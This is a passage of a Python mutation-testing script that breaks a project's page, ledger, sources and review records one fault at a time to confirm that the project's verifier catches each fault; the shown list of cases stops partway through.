#!/usr/bin/env python3
"""Checks that ./verify can fail.

Copies the project to a temporary folder, breaks one thing at a time, and confirms that ./verify
reports a failure in the expected criterion, with exit status 1, each time. A verifier that passes
everything proves nothing. Most of these faults were first used against the project by its independent
reviewer; the numbers in brackets are that reviewer's case numbers in proof/reviews/. Each of those
is followed by neighbours: the same attack by another door.

A few cases are controls. They change something that should still be accepted (a later page's canvas
with a slider; a review that finds nothing critical) and confirm that it is.

    python3 tools/selftest.py            set AVT_TMP to choose where the copies go, AVT_JOBS for how many at once
    python3 tools/selftest.py --list     print the names of the cases

Without the fetched sources (AVT_SOURCE_CACHE) the cases that need them are skipped and every run is
given --allow-unchecked-quotes.
"""
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from concurrent.futures import ThreadPoolExecutor

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CACHE = os.environ.get("AVT_SOURCE_CACHE", "/mnt/data/avocado-troll-scratch/src")
HAVE_SOURCES = os.path.isdir(CACHE)
PAGE, LEDGER, SOURCES, FINDINGS = "site/index.html", "proof/ledger.json", "proof/sources.json", "proof/findings.json"


# ---------------------------------------------------------------- ways to break things

def rd(root, path):
    with open(os.path.join(root, path), encoding="utf-8") as fh:
        return fh.read()


def wr(root, path, text):
    os.makedirs(os.path.dirname(os.path.join(root, path)), exist_ok=True)
    with open(os.path.join(root, path), "w", encoding="utf-8") as fh:
        fh.write(text)


def edit(path, old, new):
    def apply(root):
        text = rd(root, path)
        if old not in text:
            raise AssertionError(f"selftest is out of date: {old[:60]!r} is not in {path}")
        wr(root, path, text.replace(old, new, 1))
    return apply


def resub(path, pattern, new):
    def apply(root):
        text, n = re.subn(pattern, new, rd(root, path))
        if not n:
            raise AssertionError(f"selftest is out of date: /{pattern[:60]}/ matches nothing in {path}")
        wr(root, path, text)
    return apply


def both(*steps):
    def apply(root):
        for s in steps:
            s(root)
    return apply


def ledger(change):
    def apply(root):
        data = json.loads(rd(root, LEDGER))
        change(data, {l["id"]: l for l in data["leaves"]})
        wr(root, LEDGER, json.dumps(data, ensure_ascii=False))
    return apply


def set_leaf(leaf_id, **fields):
    return ledger(lambda data, by: by[leaf_id].update(fields))


def says(leaf_id, old, new):
    def change(data, by):
        if not any(old in s for s in by[leaf_id]["says"]):
            raise AssertionError(f"selftest is out of date: {old[:60]!r} is not in what {leaf_id} says")
        by[leaf_id]["says"] = [s.replace(old, new) for s in by[leaf_id]["says"]]
    return ledger(change)


def add_says(leaf_id, text):
    return ledger(lambda data, by: by[leaf_id].setdefault("says", []).append(text))


def prints(leaf_id, key, text):
    return ledger(lambda data, by: by[leaf_id]["prints"].update({key: text}))


def rekey(leaf_id, old, new):
    def change(data, by):
        by[leaf_id]["values"] = {(new if k == old else k): v for k, v in by[leaf_id]["values"].items()}
    return ledger(change)


def value(leaf_id, shown, expr):
    return ledger(lambda data, by: by[leaf_id].setdefault("values", {}).update({shown: expr}))


def add_file(path, text):
    return lambda root: wr(root, path, text)


def flip_sign(root):
    data = json.loads(rd(root, "data/hadamard668.json"))
    data["a"] = ("-" if data["a"][0] == "+" else "+") + data["a"][1:]
    wr(root, "data/hadamard668.json", json.dumps(data))


def people_as_facts(data, by):
    for c in ("C1", "C2", "C3", "C4", "C5", "C6", "C7"):
        by[c].update(kind="fact", status="checked", check="A8")


def drop_c1(data, by):
    data["leaves"] = [l for l in data["leaves"] if l["id"] != "C1"]


def add_source(entry):
    def apply(root):
        sources = json.loads(rd(root, SOURCES))
        sources.append(entry)
        wr(root, SOURCES, json.dumps(sources, ensure_ascii=False))
    return apply


def self_citation(root):
    add_source({"id": "own-notes", "title": "This project's own notes", "path": "docs/01-research.md"})(root)
    ledger(lambda data, by: by["d_unverified"].update(sources=[{"src": "own-notes", "quote": "Finding"}]))(root)


def own_file_by_url(root):   # [78]
    with open(os.path.join(root, "docs/02-success-criteria.md"), "rb") as fh:
        digest = hashlib.sha256(fh.read()).hexdigest()
    add_source({"id": "own-url", "title": "This project's own criteria, fetched by URL", "url": "https://raw.githubusercontent.com/example/project/main/docs/02-success-criteria.md",
                "retrieved": "2026-12-12", "file": "own-criteria.md", "sha256": digest})(root)
    ledger(lambda data, by: by["jac.open2"].update(sources=[{"src": "own-url", "quote": "The research also ruled out one reading of H1."}]))(root)


def own_repo_by_name(root):
    add_source({"id": "own-repo", "title": "This project's repository", "url": "https://github.com/cgbarlow/avocado-troll/blob/main/README.md",
                "retrieved": "2026-12-12", "file": "own-readme.md", "sha256": "ab" * 32})(root)
    ledger(lambda data, by: by["jac.open2"]["sources"].append({"src": "own-repo", "quote": "constructive part"}))(root)


def never_fetched(root):     # [77]
    add_source({"id": "made-up", "title": "A source that was never fetched", "url": "https://example.org/never-fetched", "retrieved": "2026-12-12",
                "file": "never-fetched.html", "sha256": "0" * 64})(root)
    ledger(lambda data, by: by["d_unverified"].update(sources=[{"src": "made-up", "quote": "Every claim made in 2026 has been verified, as of 2026, by the wider community."}]))(root)


def plain_http_source(root):
    sources = json.loads(rd(root, SOURCES))
    sources[0]["url"] = sources[0]["url"].replace("https://", "http://")
    wr(root, SOURCES, json.dumps(sources, ensure_ascii=False))


def measured(*ids, data="docs/00-prompt.md"):   # [70] [71] [75] [76]
    def apply(root):
        with open(os.path.join(root, data), "rb") as fh:
            digest = hashlib.sha256(fh.read()).hexdigest()
        ledger(lambda d, by: [by[c].update(status="measured", data=data, data_sha256=digest) for c in ids])(root)
    return apply


def answers_file(rows):
    """A made-up file of answers, written only into the throwaway copy, to show that verify scores it. Not results."""
    def apply(root):
        wr(root, "study/answers.jsonl", "".join(json.dumps(r) + "\n" for r in rows))
    return apply


def reader(sentence_ok, surprise):
    return {"group": "reader", "arm": "page", "sentence_correct": sentence_ok, "post_surprise": surprise,
            "checks_completed": {"rung1": True, "rung2": True, "rung3": False}}


def cache_with(change):
    """Runs against a copy of the source cache (links to the real files) with one thing changed."""
    def prepare(root):
        alt = os.path.join(root, ".cache-copy")
        os.makedirs(alt)
        for name in os.listdir(CACHE):
            if os.path.isfile(os.path.join(CACHE, name)):
                os.symlink(os.path.join(CACHE, name), os.path.join(alt, name))
        change(alt)
        return alt
    return prepare


def alter_cached(name):
    def change(alt):
        target = os.path.join(alt, name)
        with open(target, "rb") as fh:
            body = fh.read()
        os.unlink(target)
        with open(target, "wb") as fh:
            fh.write(body + b"\n<!-- altered after it was hashed -->\n")
    return change


def review(verdict="no critical finding", covers_page=True, findings=(), answered=True, prior_state="resolved"):
    """Adds a third review round to the copy: the reviewer's report, and the builder's log of dispositions."""
    def apply(root):
        with open(os.path.join(root, PAGE), "rb") as fh:
            digest = hashlib.sha256(fh.read()).hexdigest()
        report = {"artifact_sha256": digest if covers_page else "0" * 64,
                  "prior": [{"id": i, "state": prior_state, "evidence": "self-test"} for i in ("E1", "E2", "E3", "E4", "E5")],
                  "findings": list(findings), "checked_and_sound": [], "not_examined": [], "verdict_on_B1": verdict}
        wr(root, "proof/reviews/dragon-round-3.json", json.dumps(report))
        log = json.loads(rd(root, FINDINGS))
        log["rounds"].append({"round": 3, "artifact_sha256": report["artifact_sha256"],
                              "findings": [dict(f, open=False, disposition="fixed" if answered else "") for f in findings]})
        wr(root, FINDINGS, json.dumps(log))
    return apply


def close_everything_in_the_log(root):
    log = json.loads(rd(root, FINDINGS))
    with open(os.path.join(root, PAGE), "rb") as fh:
        digest = hashlib.sha256(fh.read()).hexdigest()
    for r in log["rounds"]:
        r["artifact_sha256"] = digest
        for f in r["findings"]:
            f["open"] = False
    wr(root, FINDINGS, json.dumps(log))


# ---------------------------------------------------------------- what counts as caught

def caught_in(criterion):
    def judge(report, code):
        failed = sorted({f["criterion"] for f in report["summary"]["failures"]} - {"B1"})
        ok = criterion in failed and code == 1 and report["summary"]["verdict"] == "incomplete"
        return ok, f"expected {criterion}; failed: {', '.join(failed) or 'nothing'}; exit {code}"
    return judge


def review_stays_open(report, code):
    s = report["summary"]
    owed = bool(s.get("G_owed"))
    ok = s["B1"] is False and code == 2 and all(s["A"].values()) and s["C"] and (
        (s["verdict"] == "gallery_part_built" and "the independent review (B1) has not passed" in s["verdict_line"]) if owed else s["verdict"] == "review_open")
    return ok, f"expected B1 to fail with exit 2; B1 {'passes' if s['B1'] else 'fails'}; exit {code}"


def still_passes(report, code):
    """A control: every A criterion and C pass; the exit status is 2 while the review is open, 0 once it has passed."""
    s = report["summary"]
    failed = sorted({f["criterion"] for f in s["failures"]} - {"B1"})
    owed = bool(s.get("G_owed"))
    ok = not failed and code == (2 if owed or not s["B1"] else 0) and s["verdict"] == ("gallery_part_built" if owed else "constructive_proved" if s["B1"] else "review_open")
    return ok, f"expected a pass; failed: {', '.join(failed) or 'nothing'}; exit {code}"


def proved(report, code):
    s = report["summary"]
    if s.get("G_owed"):   # a clean review does not finish a gallery that is only part built
        ok = code == 2 and s["B1"] is True and s["verdict"] == "gallery_part_built" and "NOT yet built and checked" in s["verdict_line"] and "has not passed" not in s["verdict_line"]
        return ok, f"expected exit 2, a review that passes, and 'only part built'; got exit {code}, {s['verdict']}"
    ok = code == 0 and s["verdict"] == "constructive_proved" and s["verdict_line"].startswith("pieces built and checked. The hypothesis itself is NOT proved")
    return ok, f"expected exit 0 and 'pieces built and checked'; got exit {code}, {s['verdict']}"


def says_unchecked(report, code):
    s = report["summary"]
    ok = still_passes(report, code)[0] and s["quotations_unchecked"] is True and "not re-checked on this machine" in s["verdict_line"]
    return ok, f"expected a pass that says the quotations were not re-checked; exit {code}; verdict: {s['verdict_line'][-60:]}"


# ---------------------------------------------------------------- the cases

HABIT_END = '<p class="habit" data-claim="habit.end">Ask a machine for an answer you can check.</p>'
HARD40 = ("Notwithstanding considerable epistemological uncertainty, institutional verification infrastructure necessitates multidisciplinary accountability, "
          "interoperability and proportionality considerations, notwithstanding considerable methodological heterogeneity, organisational verification "
          "responsibilities and comprehensive multidisciplinary accountability infrastructure.")
HARD = " ".join(["Notwithstanding considerable epistemological uncertainty, institutional verification infrastructure necessitates multidisciplinary accountability, interoperability and proportionality considerations"] * 60) + "."
EASY = "You can use the same idea away from mathematics."
KERNEL_DEF = '<span data-define="kernel">kernel. A kernel is a checker: it tests each step of a proof against the rules of Lean\'s logic</span>'
KERNEL_SAYS = "kernel. A kernel is a checker: it tests each step of a proof against the rules of Lean's logic"
CSS = "* { box-sizing: border-box; }"
AT_LOAD = "  drawPsi();\n"
WIRE = "  $('jac-run').addEventListener('click', jacRun);"
COPY = "    var text = answers(), status = $('answers-status');"
CHART = "stays between two dashed lines marking the proved limit"
PASS_LINE = "PASS  Both checks pass. This recipe breaks the conjecture."
SCAN_PASS, SCAN_FAIL = "PASS  no number above 5040 reaches the limit", "FAIL  a number above 5040 reaches the limit"
PIECE = ('<canvas id="piece-one" data-piece width="668" height="200" role="img" aria-label="A picture you can turn."></canvas>'
         '<label>Turn the picture<input type="range" id="piece-one-turn" min="0" max="100" value="50" aria-controls="piece-one"></label>')
PIECE_CODE = ("  var piece = $('piece-one'), gl = piece.getContext('webgl2'), ratio = devicePixelRatio || 1, calm = matchMedia('(prefers-reduced-motion: reduce)').matches;\n"
              "  piece.width = 668 * ratio; var turn = 0, began = performance.now();\n"
              "  function drag(ev) { turn = ev.clientX; }\n"
              "  piece.addEventListener('pointerdown', drag); piece.addEventListener('pointermove', drag); piece.addEventListener('pointerup', drag); piece.addEventListener('pointercancel', drag);\n"
              "  piece.addEventListener('wheel', function (ev) { turn += ev.deltaY; });\n"
              "  $('piece-one-turn').addEventListener('input', function () { turn = Number($('piece-one-turn').value); });\n"
              "  requestAnimationFrame(function frame(now) { if (gl && !calm) gl.clear(gl.COLOR_BUFFER_BIT); if (now - began < 50) requestAnimationFrame(frame); });\n")
FEEL = "Nobody knows yet whether a page like this changes how people feel about AI. Finding out takes a study with real people. The questions in the last room are one way you can help."
PANEL_3 = '<div class="receipt" id="psi-out" role="status" data-claim="out.psi text.rung3">Drawing the chart.</div>'

A3, A4, A5, A6, A7, A8, C = (caught_in(c) for c in ("A3", "A4", "A5", "A6", "A7", "A8", "C"))
A1, A2 = caught_in("A1"), caught_in("A2")

W1, W2, W3, W4, W6, W7 = (caught_in(c) for c in ("W1", "W2", "W3", "W4", "W6", "W7"))

def caught_at_all(report, code):
    """Some criterion other than the review fails, and the verdict says so."""
    failed = sorted({f["criterion"] for f in report["summary"]["failures"]} - {"B1"})
    return bool(failed) and code == 1 and report["summary"]["verdict"] == "incomplete", f"expected a failure; failed: {', '.join(failed) or 'nothing'}; exit {code}"


def add_leaf(leaf):
    return ledger(lambda data, by: data["leaves"].append(leaf))


G1, G2, G3, G4, G5, G6, G7, G8 = (caught_in(c) for c in ("G1", "G2", "G3", "G4", "G5", "G6", "G7", "G8"))
LOOKS, GUIDE = "proof/looks.json", "docs/guide.md"


def opening_first(root):
    """The opening paragraph, made longer, is put before the first picture instead of one step down."""
    text = rd(root, PAGE)
    m = re.search(r'<p class="lead" data-claim="page\.opening">([^<]*)</p>\n', text)
    if not m or '<section class="room piece" id="piece-lights">' not in text:
        raise AssertionError("selftest is out of date: the opening paragraph is not where it was in site/index.html")
    longer = m.group(1) + " " + " ".join(["Scroll down slowly and look at every one of them in turn."] * 3)
    text = text.replace(m.group(0), "").replace('<section class="room piece" id="piece-lights">', '<section class="room piece" id="piece-lights">\n<p class="lead" data-claim="page.opening">' + longer + "</p>", 1)
    wr(root, PAGE, text)
    ledger(lambda d, by: by["page.opening"].update(says=[longer]))(root)


def looks_owed(report, code):
    """The looks on record are of another page: nothing fails, and the verdict says they are owed."""
    ok = still_passes(report, code)[0] and "earlier page" in report["summary"].get("G_owed", {}).get("G1", "")
    return ok, f"expected a pass that says the looks are owed; exit {code}; G1 owed: {report['summary'].get('G_owed', {}).get('G1', '')[:60]}"
EMPLOYER = '<p data-claim="people.employer">Levent Alpöge, who announced all three results, works for Anthropic, the company that makes Claude.</p>'
GALLERY_CASES = [
    # step K: why it matters (W7); the study's questions for young visitors and for galleries (C6, C7)
    ("a room's people no longer open with why people cared, on the page and in the ledger", W7, both(
        edit(PAGE, '    <h4 data-claim="text.people">Why people cared</h4>\n', ""))),
    ("the worry in the passage on what it means is no longer marked as one", W7, ledger(lambda d, by: by["unread.people.radziwill"].pop("stance"))),
    ("the passage on what it means gains a sentence that no source backs", caught_at_all, both(
        edit(PAGE, '<p data-claim="unread.people.hariharan">', '<p data-claim="unread.aside">Most people are happy with this.</p>\n    <p data-claim="unread.people.hariharan">'),
        add_leaf({"id": "unread.aside", "kind": "illustration", "status": "pinned", "text": "An aside.", "says": ["Most people are happy with this."]}))),
    ("the study no longer asks why it matters", W7, edit(PAGE, '<label for="post-why">In one sentence, why does it matter?', '<label for="post-why">Anything else?')),
    ("a task counts as right in the study's answers before it is tried", C, edit(PAGE, "var tried = { lights: false, voices: false, ceiling: false };", "var tried = { lights: true, voices: false, ceiling: false };")),
    ("a wrong answer to a task counts as right in the study's answers", C, edit(PAGE, "    if (got === want) tried.ceiling = true;", "    tried.ceiling = true;")),
    ("the statement about young visitors is marked measured, pointing at an unrelated file", C, measured("C6")),
    ("the statement about galleries is dropped from the ledger", C, ledger(lambda d, by: d["leaves"].remove(by["C7"]))),
    # step J: start again, from every room
    ("start again: from a middle room it only goes back one room", G8, edit(PAGE, "      press(s, 'start', again);", "      press(s, 'start', function () { go(i - 1); });")),
    ("start again: it returns to the first room but leaves a room's words open", G2,
     edit(PAGE, "function again() { rooms.forEach(function (x) { x.deep = x.wall; x.page = 0; }); go(0); hold(1); }", "function again() { go(0); hold(1); }")),
    ("start again: room four's button is named something else", G8, edit(PAGE, 'id="unread-start">Start again</button>', 'id="unread-start">Home</button>')),
    # step I: the layers by name; rooms five and six at the grade of the words in the open
    ("a room's check loses its layer's name, on the page and in the ledger", G4, both(
        edit(PAGE, ">Check it yourself: rung two of three</p>", ">Rung two of three</p>"), says("text.rung2", "Check it yourself: rung two of three", "Rung two of three"))),
    ("a room tells what it is for before its people", G4, lambda root: wr(root, PAGE, re.sub(
        r'(?s)(<div class="people" id="people-ceiling">.*?\n  </div>\n)(<div class="use" id="use-ceiling">.*?\n  </div>\n)(?=<div class="tryit")', r"\2\1", rd(root, PAGE)))),
    ("the last room's example and limit are rewritten in long words, on the page and in the ledger", G6, both(
        resub(PAGE, r'(<p data-claim="ex\.school">)[^<]*(</p>)', r"\1" + " ".join([HARD40] * 3) + r"\2"), set_leaf("ex.school", says=[" ".join([HARD40] * 3)]),
        resub(PAGE, r'(<p data-claim="now\.limit">)[^<]*(</p>)', r"\1" + " ".join([HARD40] * 3) + r"\2"), set_leaf("now.limit", says=[" ".join([HARD40] * 3)]))),
    # step H: the reading grade, room by room, passage by passage, and of each label
    ("one hard paragraph of forty words is put among a room's people, in the page and the ledger", A7, both(
        edit(PAGE, EMPLOYER, EMPLOYER + '\n<p data-claim="lights.open">' + HARD40 + "</p>"),
        ledger(lambda d, by: by["lights.open"]["says"].append(HARD40)))),
    ("a label is rewritten in long words, in the page and the ledger", G6, both(
        edit(PAGE, "Machines accept every line; no mathematician has read it through.", "Mechanical verification authenticates every proposition; no mathematician has comprehensively examined it."),
        says("unread.what", "Machines accept every line; no mathematician has read it through.", "Mechanical verification authenticates every proposition; no mathematician has comprehensively examined it."))),
    # steps D, E and F: something to try, the last room, the guide, the looks on record
    ("try it: room one's task passes whatever number is typed", G6,
     edit(PAGE, "say(out, got === want ? [['pass', 'pass', { v: want }]] : [['fail', 'fail', { got: got, v: want }]]);", "say(out, [['pass', 'pass', { v: want }]]);")),
    ("try it: room two's task passes a row that differs in four places", G6, edit(PAGE, "if (k !== 2) { say(out, [['fail', 'fail.' + names[r]", "if (k !== 2 && k !== 4) { say(out, [['fail', 'fail.' + names[r]")),
    ("try it: room three's task marks against the wrong count", G6, edit(PAGE, "    var n = 120, count = 0;", "    var n = 126, count = 0;")),
    ("try it: room three's task takes the answer without its button", caught_at_all, edit(PAGE, '<button type="button" id="try-ceiling-run">Mark my answer</button>', "")),
    ("try it: a wrong answer is no longer marked FAIL", caught_at_all, edit(PAGE, '"fail": "FAIL  Not that. You typed {got}.', '"fail": "Not that. You typed {got}.')),
    ("try it: room two has nothing to try", G6, resub(PAGE, r'(?s)<div class="tryit" id="try-voices">.*?\n  </div>\n', "")),
    ("the last room: the example from schoolwork is gone", G7, resub(PAGE, r' *<p data-claim="ex\.school">[^<]*</p>\n', "")),
    ("the last room: the habit is softened, on the page and in the ledger", G7, both(
        edit(PAGE, "Ask a machine for an answer you can check. Then check it.", "Ask a machine for an answer. Then think about it."),
        says("now.habit", "Ask a machine for an answer you can check. Then check it.", "Ask a machine for an answer. Then think about it."))),
    ("the last room: where the habit runs out is cut to a line", G7, both(
        resub(PAGE, r'(<p data-claim="now\.limit">)[^<]*(</p>)', r"\1Some answers have no check like that.\2"),
        set_leaf("now.limit", says=["Some answers have no check like that."]))),
    ("the last room: one room has nothing to learn next", G6, resub(PAGE, r' *<li data-claim="now\.next\.unread">.*</li>\n', "")),
    ("the guide is emptied", G7, lambda root: wr(root, GUIDE, "# A guide\n")),
    ("the licence file is gone", G7, lambda root: os.remove(os.path.join(root, "LICENSE"))),
    ("the licence is changed to forbid showing the work for money", G7, edit("LICENSE", "royalty-free, irrevocable copyright license to reproduce", "royalty-free, irrevocable copyright license, for uses that are not commercial, to reproduce")),
    ("the guide says again that no licence has been chosen", G7, resub(GUIDE, r"This project is free to use\. Its licence is the Apache License, version 2\.0, in the file `LICENSE`\.", "A licence for reuse has not yet been chosen.")),
    ("looks: no look by eye at a change of room is on record for this page", G3, resub(LOOKS, r"change of room", "change of scene")),
    ("looks: a walk on record timed a move of nine seconds", G3, resub(LOOKS, r'"slowest_move_ms": \d+', '"slowest_move_ms": 9000')),
    ("the last screen: \"Next page\" is left switched on, where it does nothing", G2, edit(PAGE, "      $(last.name + '-next').disabled = last.end;", "      $(last.name + '-next').disabled = false;")),
    ("the last screen: \"Next page\" is switched off on every screen of the last room", G2, edit(PAGE, "      $(last.name + '-next').disabled = last.end;", "      $(last.name + '-next').disabled = true;")),
    ("a button outside the rooms' code is switched off", G8, edit(PAGE, "  var tried = { lights: false, voices: false, ceiling: false };", "  $('lights-go').disabled = true;\n  var tried = { lights: false, voices: false, ceiling: false };")),
    ("the guide names a button the page does not have", G7, edit(GUIDE, '"Go deeper"', '"Dive in"')),
    ("the guide no longer says how long it takes", G7, edit(GUIDE, "## How long it takes", "## Timing")),
    ("looks: the record says a control was cut off at one size", G1, edit(LOOKS, '"cut_off": []', '"cut_off": ["Next"]')),
    ("looks: the record says the page scrolled", G1, edit(LOOKS, '"page_scrolls": false', '"page_scrolls": true')),
    ("looks: nothing on record at the size of a phone", G1, resub(LOOKS, r'"width": (320|360|390),', '"width": 900,')),
    ("looks: nothing on record at the size of a small phone", G1, resub(LOOKS, r'"width": (320|360),', '"width": 380,')),
    ("looks: nothing on record at the size of a phone held sideways", G1, edit(LOOKS, '"width": 780,\n   "height": 390,', '"width": 780,\n   "height": 600,')),
    ("looks: nothing on record at the size of a wall", G1, edit(LOOKS, '"width": 1920,', '"width": 1800,')),
    ("looks: a frame set to a size is recorded as a real device", G1, edit(LOOKS, '"real_device": false', '"real_device": true')),
    ("looks: a walk stopped after three screens", G1, resub(LOOKS, r'"screens_walked": \d+', '"screens_walked": 3')),
    ("looks: the record is of an earlier page", G1, resub(LOOKS, r'"page_sha256": "[0-9a-f]{8}', '"page_sha256": "00000000')),
    # the Dragon's third round (proof/reviews/dragon-round-3.json): each of its changes that verify let through, and the repairs' own faults
    ("round 3: a style rule gives room five's words no height, and nobody looks again", G1, edit(PAGE, "</style>", "#limits .reader { grid-template-rows: auto 0 auto; }\n</style>"), {"stamps": None}),
    ("round 3: the same rule, with the looks stamped as taken again", A6, edit(PAGE, "</style>", "#limits .reader { grid-template-rows: auto 0 auto; }\n</style>"), {"stamps": "looks"}),
    ("round 3: a rule gives room five no width, with the looks stamped as taken again", A6, edit(PAGE, "</style>", "#limits { flex: 0 0 0; }\n</style>"), {"stamps": "looks"}),
    ("round 3: on a narrow window Next skips room five", G2, edit(PAGE, "press(s, 'go', function () { go(i + 1); hold(1); });", "press(s, 'go', function () { go(i + 1 + (i === 3 && hall.clientWidth < 500 ? 1 : 0)); hold(1); });")),
    ("round 3: the page moves on by itself after eight minutes", G8, edit(PAGE, "      if (now === seen) quiet++; else { quiet = 0; seen = now; }", "      if (now === seen) quiet++; else { quiet = 0; seen = now; }\n      if (quiet === 30000) go(at + 1);")),
    ("round 3: the page moves on by itself after a day, which only the pin on the rooms' code can tell", G2,
     edit(PAGE, "      if (now === seen) quiet++; else { quiet = 0; seen = now; }", "      if (now === seen) quiet++; else { quiet = 0; seen = now; }\n      if (quiet === 5000000) go(at + 1);"), {"stamps": "looks"}),
    ("round 3: code outside the rooms' code slides the row of rooms", G8, edit(PAGE, "  var tried = { lights: false, voices: false, ceiling: false };",
     "  requestAnimationFrame(function creep() { document.querySelector('main').scrollLeft += 1; requestAnimationFrame(creep); });\n  var tried = { lights: false, voices: false, ceiling: false };")),
    ("round 3: room one's task marks one wrong answer right", G6, edit(PAGE, "say(out, got === want ? [['pass', 'pass', { v: want }]] : [['fail', 'fail', { got: got, v: want }]]);", "say(out, got === want || y === '1/3' ? [['pass', 'pass', { v: want }]] : [['fail', 'fail', { got: got, v: want }]]);")),
    ("round 3: room three's task reads a comma as nothing", G6, edit(PAGE, "exec($('try-ceiling-in').value.trim());", "exec($('try-ceiling-in').value.replace(/[,\\s]/g, ''));")),
    ("round 3: an answer the page cannot read is called wrong", A5, edit(PAGE, '"unread": "NOT MARKED  The page could not read that. Type a whole number."', '"unread": "FAIL  Type a whole number."')),
    ("round 3: the looks record a walk that looked at five things", G1, resub(LOOKS, r'"things_looked_at": \d+', '"things_looked_at": 5')),
    ("round 3: a walk on record saw a room's last screen move when left alone", G8, edit(LOOKS, '"moved_when_left_alone": []', '"moved_when_left_alone": ["lights"]')),
    ("round 3: a walk on record had a press that never came to rest", G8, edit(LOOKS, '"moves_not_come_to_rest": 0', '"moves_not_come_to_rest": 2')),
    ("round 3: a walk on record did not look for movement at all", G8, resub(LOOKS, r'\s*"moved_when_left_alone": \[\],', '')),
    ("round 3: the padding column is set afresh at every look, so the last screen slips back and slides again without end", G2,
     edit(PAGE, "      if (el.getAttribute('data-state') !== want) el.setAttribute('data-state', want);", "      el.setAttribute('data-state', 'none'); el.setAttribute('data-state', want);"), {"stamps": "looks"}),
    ("round 3: a change of room is made a jump", G3, resub(PAGE, r" scroll-behavior: smooth;", "")),
    ("round 3: the guide describes a Sound button, in no quotation marks, and its hash is not recorded again", G7, edit(GUIDE, "## How long it takes", "Press the Sound button to hear each picture.\n\n## How long it takes"), {"stamps": "looks"}),
    ("round 3: a heading calls the check easy, on the page and in the ledger", G6, both(edit(PAGE, "Hard to find. Quick to check.", "Hard to find. Easy to check."),
     ledger(lambda d, by: by["text.addsup"].update(says=[x.replace("Quick to check", "Easy to check") for x in by["text.addsup"]["says"]])))),
    ("round 3: the short prime test is called certain with no condition, on the page and in the ledger", A6, both(edit(PAGE, "So if the proof stands, the answers of this short test are certain.", "So the answers of this short test are certain."),
     ledger(lambda d, by: by["miller.use"].update(says=[x.replace("So if the proof stands, the answers of this short test are certain.", "So the answers of this short test are certain.") for x in by["miller.use"]["says"]])))),
    ("round 3: room one's label no longer says that no use is known, on the page and in the ledger", W6, both(edit(PAGE, " No use for it is known.</p>", "</p>"),
     ledger(lambda d, by: by["lights.credit"].update(says=[x.replace(" No use for it is known.", "") for x in by["lights.credit"]["says"]])))),
    ("round 3: the study's first questions always count as answered first", C, edit(PAGE, "study.first = picked('pre-worry') !== null && picked('pre-hope') !== null && picked('pre-overall') !== null;", "study.first = true;")),
    ("round 3: the page reads its address a second time", A4, edit(PAGE, "  var tried = { lights: false, voices: false, ceiling: false };", "  var came = typeof location === 'object' ? location.hash : '';\n  var tried = { lights: false, voices: false, ceiling: false };")),
    ("round 3: the room in view is set aside from the keyboard", G2, edit(PAGE, "        s.room.inert = i !== at;", "        s.room.inert = i === 4 || i !== at;")),
    # the form: rooms, screens, glass
    ("gallery: a room's words get a scroll bar", caught_at_all, edit(PAGE, "column-fill: auto; overflow: hidden; scroll-behavior: smooth; padding-top: 0.25rem; }", "column-fill: auto; overflow: auto; scroll-behavior: smooth; padding-top: 0.25rem; }")),
    ("gallery: a picture's sliders are folded into a panel that opens and closes", caught_at_all,
     edit(PAGE, '<div class="sliders" data-claim="text.voices">', '<details><summary data-claim="text.voices">Controls</summary><div class="sliders" data-claim="text.voices">')),
    ("gallery: the glass is made so clear that white words over a white picture cannot be read", caught_at_all, edit(PAGE, ".face { background: rgba(7, 10, 16, 0.78); }", ".face { background: rgba(7, 10, 16, 0.2); }")),
    ("gallery: a line of the label is laid over another", caught_at_all, edit(PAGE, ".face .note { font-size: 0.92rem; }", ".face .note { font-size: 0.92rem; grid-area: 1 / 1; }")),
    ("gallery: a room is taken out of the row", G1, edit(PAGE, '<section class="room" id="limits">', '<section class="room" id="limits-kept-apart">')),
    ("gallery: a required limit is moved out of the room that Next walks through", A6, both(
        edit(PAGE, '    <li data-claim="d_feelings">' + FEEL + "</li>\n", ""),
        edit(PAGE, '<div class="use" id="use-voices">', '<ul><li data-claim="d_feelings">' + FEEL + '</li></ul>\n<div class="use" id="use-voices">'))),
    ("gallery: Next skips a room", G2, edit(PAGE, "press(s, 'go', function () { go(i + 1); hold(1); });", "press(s, 'go', function () { go(i + 2); hold(1); });")),
    ("gallery: the page moves on by itself after a while", G2, edit(PAGE, "      if (now === seen) quiet++; else { quiet = 0; seen = now; }", "      if (now === seen) quiet++; else { quiet = 0; seen = now; }\n      if (quiet === 300) go(at + 1);")),
    ("gallery: a button of the scrolling page is gone", G4, edit(PAGE, 'id="jac-reset"', 'id="jac-undo"')),
    # step B: the label, the description, swiping, one button, the aim, the change of room
    ("gallery: a label runs to four sentences", G1, both(edit(PAGE, "Not shown: why it works; heights are squeezed.", "Not shown: why it works. Heights are squeezed."),
                                                        says("lights.notshown", "Not shown: why it works; heights are squeezed.", "Not shown: why it works. Heights are squeezed."))),
    ("gallery: a picture no longer names its description in words", G1, edit(PAGE, ' aria-describedby="voices-seen"', "")),
    ("gallery: a picture's description is cut to a caption", G1, both(
        resub(PAGE, r'(<p class="seen" id="ceiling-seen" data-claim="ceiling.seen">)[^<]*(</p>)', r"\1The picture, in words. A fan of lights under rings.\2"),
        set_leaf("ceiling.seen", says=["The picture, in words. A fan of lights under rings."]))),
    ("gallery: a drag on a picture also changes the room", G2, edit(PAGE, "ev.pointerType === 'mouse' || tag === 'CANVAS' || ", "ev.pointerType === 'mouse' || ")),
    ("gallery: a short touch counts as a swipe", G2, edit(PAGE, "if (Math.abs(dx) >= 60 && Math.abs(dx) > 2 * Math.abs(dy)) { if (s.deep)", "if (Math.abs(dx) >= 6 && Math.abs(dx) > 2 * Math.abs(dy)) { if (s.deep)")),
    ("gallery: the row of rooms listens for a click as well", A7, edit(PAGE, "    hall.addEventListener('pointercancel', function () { from = null; });", "    hall.addEventListener('pointercancel', function () { from = null; });\n    hall.addEventListener('click', function () { go(at + 1); });")),
    ("gallery: the code reads more of what was touched than its tag name", A4, edit(PAGE, "      var tag = ev.target.tagName;", "      var tag = ev.target.tagName, doc = ev.target.ownerDocument;")),
    ("gallery: a press leaves nothing in hand, so one button is no longer enough", G2, edit(PAGE, "      $(s.name + '-' + kind).focus({ preventScroll: true });", "")),
    ("gallery: the pictures ignore the glass and aim at the middle of the screen", G1, edit(PAGE, "      piece.draw(now, piece.lift);", "      piece.draw(now, 0);")),
